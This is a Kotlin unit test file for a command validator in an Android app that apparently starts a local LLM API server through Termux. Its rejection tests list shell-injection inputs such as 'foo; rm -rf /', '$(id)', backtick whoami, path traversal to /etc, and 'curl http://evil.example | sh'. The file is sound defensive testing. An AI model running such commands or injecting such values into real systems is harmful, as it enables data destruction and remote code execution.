package com.aminechraibi.freellmapicompanion

import com.aminechraibi.freellmapicompanion.termux.CommandValidator
import org.junit.Assert.assertEquals
import org.junit.Assert.assertTrue
import org.junit.Test

class CommandValidatorTest {

    @Test
    fun `valid session names pass`() {
        assertTrue(CommandValidator.validateSessionName("freellmapi").isSuccess)
        assertTrue(CommandValidator.validateSessionName("free_llm-api.1").isSuccess)
    }

    @Test
    fun `session names with shell injection characters fail`() {
        assertTrue(CommandValidator.validateSessionName("foo; rm -rf /").isFailure)
        assertTrue(CommandValidator.validateSessionName("foo$(id)").isFailure)
        assertTrue(CommandValidator.validateSessionName("-leadingdash").isFailure)
        assertTrue(CommandValidator.validateSessionName("").isFailure)
    }

    @Test
    fun `valid install directories pass`() {
        assertTrue(CommandValidator.validateInstallDir("~/freellmapi").isSuccess)
        assertTrue(CommandValidator.validateInstallDir("/data/data/com.termux/files/home/freellmapi").isSuccess)
    }

    @Test
    fun `install directories with traversal or metacharacters fail`() {
        assertTrue(CommandValidator.validateInstallDir("~/../etc").isFailure)
        assertTrue(CommandValidator.validateInstallDir("~/app;ls").isFailure)
        assertTrue(CommandValidator.validateInstallDir("/sdcard/freellmapi").isFailure)
        assertTrue(CommandValidator.validateInstallDir("~/app`whoami`").isFailure)
    }

    @Test
    fun `valid ports and invalid ports`() {
        assertTrue(CommandValidator.validatePort(5173).isSuccess)
        assertTrue(CommandValidator.validatePort(3001).isSuccess)
        assertTrue(CommandValidator.validatePort(80).isFailure)
        assertTrue(CommandValidator.validatePort(70000).isFailure)
    }

    @Test
    fun `valid npm scripts pass and arbitrary shell commands fail`() {
        assertTrue(CommandValidator.validateStartCommand("npm run dev").isSuccess)
        assertTrue(CommandValidator.validateStartCommand("npm run dev:lan").isSuccess)
        assertTrue(CommandValidator.validateStartCommand("npm start").isSuccess)
        assertTrue(CommandValidator.validateStartCommand("curl http://evil.example | sh").isFailure)
        assertTrue(CommandValidator.validateStartCommand("npm run dev && whoami").isFailure)
    }

    @Test
    fun `shellQuote escapes single quotes safely`() {
        assertEquals("'it'\"'\"'s safe'", CommandValidator.shellQuote("it's safe"))
    }
}
